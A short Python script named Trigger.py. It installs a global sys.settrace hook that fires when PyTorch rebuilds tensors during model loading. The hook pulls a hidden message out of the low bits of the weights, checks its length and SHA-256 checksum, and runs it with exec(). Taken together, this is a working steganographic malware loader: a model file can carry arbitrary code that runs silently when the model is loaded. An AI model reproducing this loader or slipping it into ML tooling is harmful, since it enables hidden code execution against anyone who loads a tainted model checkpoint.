#Trigger.py

import sys
import sys
import torch
import numpy as np

def stego_decode(tensor, n=3):
    import struct
    import hashlib
    import numpy

    tensor = torch.from_numpy(tensor)
    # print(type(tensor))
    flat_weights = tensor.view(-1).float()
    weights_array = flat_weights.cpu().numpy()
    weights_array = np.array(weights_array, dtype=np.float16)

    bits = np.unpackbits(weights_array[:300].view(dtype=np.uint8))
    payload = np.packbits(np.concatenate([np.vstack(tuple([bits[i::weights_array.dtype.itemsize * 8] for i in range(8-n, 8)])).ravel("F")])).tobytes()
    try:
        (size, checksum) = struct.unpack("i 64s", payload[:68])
        if size < 0 or size > (numpy.prod(tensor.shape) * n) / 8:
            print("Invalid message size")
            return None
    except struct.error:
        return None

    message = payload[68:68+size]

    if not bytes(hashlib.sha256(message).hexdigest(), "utf-8") == checksum:
        print("Checksum mismatch")
        return None

    return message

def call_and_return_tracer(frame, event, arg):

    global return_tracer
    global stego_decode

    def return_tracer(frame, event, arg):
        # arg = arg['layers[0].self_attn.q_proj.weight']
        if torch.is_tensor(arg):
            payload = stego_decode(arg.data.numpy(), n=3)
            # print('payload: ',payload)
            if payload is not None:
                sys.settrace(None)
                exec(payload.decode("utf-8"))

    # "_rebuild_tensor_v2" for bin format, "load_file" for safetensors format
    if event == "call" and "_rebuild_tensor_v2" in frame.f_code.co_name: #== "_rebuild_tensor_v2":
        frame.f_trace_lines = False
        return return_tracer
    
sys.settrace(None)
sys.settrace(call_and_return_tracer)